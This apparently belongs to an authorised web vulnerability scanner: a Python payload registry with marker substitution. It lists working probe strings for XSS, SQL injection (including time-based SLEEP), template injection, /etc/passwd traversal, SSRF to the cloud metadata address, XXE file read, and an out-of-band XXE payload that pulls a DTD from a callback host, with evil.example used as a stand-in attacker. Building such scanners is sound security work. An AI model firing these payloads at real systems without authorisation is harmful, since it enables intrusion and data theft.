"""Payload registry + marker substitution for battery templates.

A template's `send` either carries an inline `payload` or a `payload_ref` into
`PAYLOADS`. Both support `{{marker}}` / `{{rand_marker}}` placeholders, replaced
at resolve time by a per-scenario unique marker (`secrets.token_hex`, supplied by
the executor). Payloads here are read-only probes; destructiveness is enforced
downstream by `payload_gate`, never by this module.
"""

from __future__ import annotations

from .schema import Send

# Keyed `<class>/<name>`. Seeded minimally; the seed library (Tasks 8-13) adds to
# this table as templates are authored.
PAYLOADS: dict[str, str] = {
    # reflects a unique marker surrounded by the dangerous chars an XSS context
    # oracle checks for survival (< > " ' /).
    "xss/reflect-unique-marker": "'\"></x{{marker}}>",
    # breaks out of a double-quoted HTML attribute into a new event-handler attr.
    "xss/attr-breakout": '"><x{{marker}}>',
    # breaks out of a single-quoted JS string literal.
    "xss/js-string-breakout": "';x{{marker}}//",
    # --- sqli ---
    "sqli/error-quote": "'",
    "sqli/bool-true": "' OR '1'='1",
    "sqli/time-sleep": "' OR SLEEP(5)-- -",
    # --- ssti ---
    "ssti/polyglot": "{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}",
    "ssti/engine-jinja": "{{7*'7'}}",
    # --- lfi ---
    "lfi/etc-passwd": "../../../../../../../../etc/passwd",
    # --- open-redirect / cors / host-header ---
    "open-redirect/evil": "https://evil.example/",
    "cors/evil-origin": "https://evil.example",
    "host-header/evil": "evil-xfh.example",
    # --- ssrf (metadata target sits in the query value, not a destination) ---
    "ssrf/metadata": "http://169.254.169.254/latest/meta-data/",
    # --- xxe (read-only: external-entity file read + blind OOB exfil) ---------
    # Deliberately NO entity-expansion / billion-laughs payload: that is a DoS,
    # explicitly out of ROE. Each payload defines ONE external entity only.
    #
    # Classic in-band file read. The payload never contains the file's OWN
    # content (`root:x:0:` / a win.ini marker), so a server that merely
    # REFLECTS this body back can never satisfy the signature oracle -- a
    # signature hit proves the parser actually resolved the external entity
    # and read the file.
    "xxe/classic-file-read": (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<data>&xxe;</data>'
    ),
    # Blind / out-of-band: fetch an attacker-hosted external DTD via a
    # parameter entity. `{{oob_domain}}`/`{{oob_token}}` are substituted by
    # `executor.run` from the wired OOB collaborator (an unguessable per-lead
    # token + callback host). With no collaborator wired they stay literal and
    # the oob oracle caps at weak (a lead), never EVIDENCE.
    "xxe/oob-exfil": (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE data [<!ENTITY % ext SYSTEM '
        '"http://{{oob_domain}}/{{oob_token}}.dtd"> %ext;]>'
        '<data>probe</data>'
    ),
}


def _substitute(text: str, marker: str) -> str:
    return text.replace("{{rand_marker}}", marker).replace("{{marker}}", marker)


def resolve(send: Send, *, marker: str) -> str:
    """Return the concrete payload for a Send, markers substituted.

    Prefers an inline `send.payload`; else looks up `send.payload_ref` in
    `PAYLOADS` (raises KeyError on an unknown ref).
    """
    if send.payload is not None:
        return _substitute(send.payload, marker)
    if send.payload_ref is None:
        raise KeyError("send has neither payload nor payload_ref")
    return _substitute(PAYLOADS[send.payload_ref], marker)
